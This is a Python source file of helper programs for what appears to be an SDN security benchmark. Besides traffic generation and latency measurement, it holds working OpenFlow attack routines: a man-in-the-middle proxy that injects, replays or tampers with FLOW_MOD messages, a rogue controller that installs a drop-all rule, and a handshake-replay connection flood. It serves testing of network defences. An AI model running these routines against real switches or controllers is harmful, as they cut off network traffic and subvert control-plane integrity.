"""Programs that bench_threats.py runs inside hosts and namespaces (system python only).

    tx     send new flows with given rates, DSCP values and sizes from a host
    rx     record the setup latency of the flows that arrive
    mitm   attacker on the network path, controlled by lines on stdin
    evil   attacker's own OpenFlow controller, installs a marked rule on any switch
    flood  connection flood with a captured first handshake message
"""
import json
import random
import selectors
import socket
import struct
import sys
import threading
import time

MARK = 0xBADC0DE                # cookie of every rule the attacker installs


def flow_mod(cookie=MARK, priority=999):
    """OpenFlow 1.3 FLOW_MOD: add a rule that matches everything and drops it."""
    b = struct.pack("!QQBBHHHIIIH2x", cookie, 0, 0, 0, 0, 0, priority, 0xffffffff, 0xffffffff, 0xffffffff, 0)
    b += struct.pack("!HH4x", 1, 4)
    return struct.pack("!BBHI", 4, 14, 8 + len(b), 1) + b


def tx(iface, dst, dur, pattern, seed, out, streams):
    """streams: [tag, flows per second, DSCP, smallest and largest frame]"""
    rng, ev, dur = random.Random(int(seed)), [], float(dur)
    for tag, rate, dscp, lo, hi in json.loads(streams):
        t = rng.random() / rate
        while t < dur:
            # burst: the flows of every second arrive within its first 200 ms
            ev.append((int(t) + (t % 1) * 0.2 if pattern == "burst" else t, tag, dscp, rng.randint(lo, hi)))
            t += 1 / rate if pattern == "steady" else rng.expovariate(rate)
    ev.sort()
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind((iface, 0))
    dst, me, sent = bytes.fromhex(dst), int(seed) & 0xff, {}
    t0, late = time.time(), 0.0
    for n, (at, tag, dscp, size) in enumerate(ev, 1):
        d = t0 + at - time.time()
        if d > 0:
            time.sleep(d)
        else:
            late = max(late, -d)
        pl = struct.pack("!IdB", n, time.time(), tag)
        pl += bytes(max(0, size - 42 - len(pl)))
        udp = struct.pack("!HHHH", 1024 + n % 60000, 9999, 8 + len(pl), 0) + pl
        ip = struct.pack("!BBHHHBBH4s4s", 0x45, dscp << 2, 20 + len(udp), 0, 0, 64, 17, 0, b"\n\0\0\1", b"\n\0\0\2")
        s.send(dst + bytes([2, me]) + struct.pack("!I", n) + b"\x08\0" + ip + udp)     # new source, new flow
        sent[tag] = sent.get(tag, 0) + 1
    json.dump({"sent": sent, "sender_late_ms": late * 1e3}, open(out, "w"))


def rx(iface, dur, out):
    """Stops early once nothing has arrived for 3 s."""
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.ntohs(0x0800))
    s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1 << 24)
    s.bind((iface, 0))
    s.settimeout(0.5)
    end, got, last = time.time() + float(dur), {}, None
    while time.time() < end and not (last and time.time() - last > 3):
        try:
            p = s.recv(2048)
        except OSError:
            continue
        if len(p) < 55 or p[23] != 17 or struct.unpack_from("!H", p, 36)[0] != 9999:
            continue
        last = time.time()
        n, ts, tag = struct.unpack_from("!IdB", p, 42)
        got.setdefault((p[7], n), (tag, (last - ts) * 1e3))
    json.dump(list(got.values()), open(out, "w"))


def mitm(listen, port, target):
    """Forwards the channel. Commands: inject | replay | tamper | target PORT"""
    st = {"target": int(target), "down": None, "pair": (), "log": b"", "tamper": False}
    lock = threading.Lock()

    def msgs(d):                                    # offsets of plaintext OpenFlow messages
        at = 0
        while at + 8 <= len(d) and d[at] == 4 and d[at + 1] < 30:
            n = struct.unpack_from("!H", d, at + 2)[0]
            if n < 8 or at + n > len(d):
                return
            yield at, d[at + 1], n
            at += n

    def pump(a, b, down):
        try:
            while d := a.recv(65536):
                if down:
                    with lock:
                        st["log"] += d
                        if st["tamper"]:
                            plain = list(msgs(d))
                            at = [o for o, t, _ in plain if t == 14]
                            if at or not plain:     # FLOW_MOD cookie, or any encrypted bytes
                                o = at[0] + 12 if at else min(12, len(d) - 1)
                                d = d[:o] + bytes([d[o] ^ 0x5a]) + d[o + 1:]
                                st["tamper"] = False
                                print("tampered", flush=True)
                        b.sendall(d)
                else:
                    b.sendall(d)
        except OSError:
            pass
        for s in (a, b):
            try:
                s.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass

    def serve():
        l = socket.create_server((listen, int(port)), backlog=64)
        print("ready", flush=True)
        while True:
            a, _ = l.accept()
            try:
                b = socket.create_connection((listen, st["target"]), 5)
            except OSError:
                try:
                    b = socket.create_connection(("127.0.0.1", st["target"]), 5)
                except OSError:
                    a.close()
                    continue
            b.settimeout(None)
            for s in (a, b):
                s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            st.update(down=a, pair=(a, b), log=b"", tamper=False)
            threading.Thread(target=pump, args=(a, b, False), daemon=True).start()
            threading.Thread(target=pump, args=(b, a, True), daemon=True).start()

    threading.Thread(target=serve, daemon=True).start()
    for line in sys.stdin:
        c = line.split()
        with lock:
            try:
                if c[0] == "inject":
                    st["down"].sendall(flow_mod())
                elif c[0] == "replay":              # rules sent earlier, or the last encrypted bytes
                    d = st["log"]
                    old = b"".join(d[o:o + n] for o, t, n in msgs(d) if t == 14)
                    st["down"].sendall(old or d[-600:])
                elif c[0] == "tamper":
                    st["tamper"] = True
                elif c[0] == "target":
                    st["target"] = int(c[1])
                    for s in st["pair"]:
                        s.shutdown(socket.SHUT_RDWR)
            except OSError as e:
                print("channel gone:", e, flush=True)
        print("did", *c, flush=True)


def evil(port):
    l = socket.create_server(("127.0.0.1", int(port)), backlog=64)

    def one(c):
        try:
            c.sendall(struct.pack("!BBHI", 4, 0, 8, 1) + struct.pack("!BBHI", 4, 5, 8, 2) + flow_mod())
            print("switch connected", flush=True)
            while c.recv(65536):
                pass
        except OSError:
            pass
    while True:
        threading.Thread(target=one, args=(l.accept()[0],), daemon=True).start()


def flood(src, host, port, rate, dur, first, out):
    """Every connection replays a captured first flight and stays until refused or for 1 s."""
    data, rate, sel = open(first, "rb").read(), float(rate), selectors.DefaultSelector()
    n = answered = errors = 0
    live, t0, end = {}, time.time(), time.time() + float(dur)

    def drop(s):
        sel.unregister(s)
        live.pop(s)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, struct.pack("ii", 1, 0))
        s.close()
    while time.time() < end:
        while n < (time.time() - t0) * rate:
            n += 1
            s = socket.socket()
            s.setblocking(False)
            try:
                s.bind((src, 0))
                s.connect_ex((host, int(port)))
            except OSError:
                errors += 1
                s.close()
                continue
            live[s] = [time.time(), False]
            sel.register(s, selectors.EVENT_WRITE)
        for k, ev in sel.select(0.002):
            s = k.fileobj
            try:
                if ev & selectors.EVENT_WRITE:
                    s.send(data)
                    sel.modify(s, selectors.EVENT_READ)
                elif s.recv(65536):
                    if not live[s][1]:
                        answered += 1
                        live[s][1] = True
                else:
                    drop(s)
            except OSError:
                drop(s)
        for s in [s for s, v in live.items() if time.time() - v[0] > 1]:
            drop(s)
    json.dump({"opened": n, "answered": answered, "errors": errors}, open(out, "w"))


if __name__ == "__main__":
    globals()[sys.argv[1]](*sys.argv[2:])
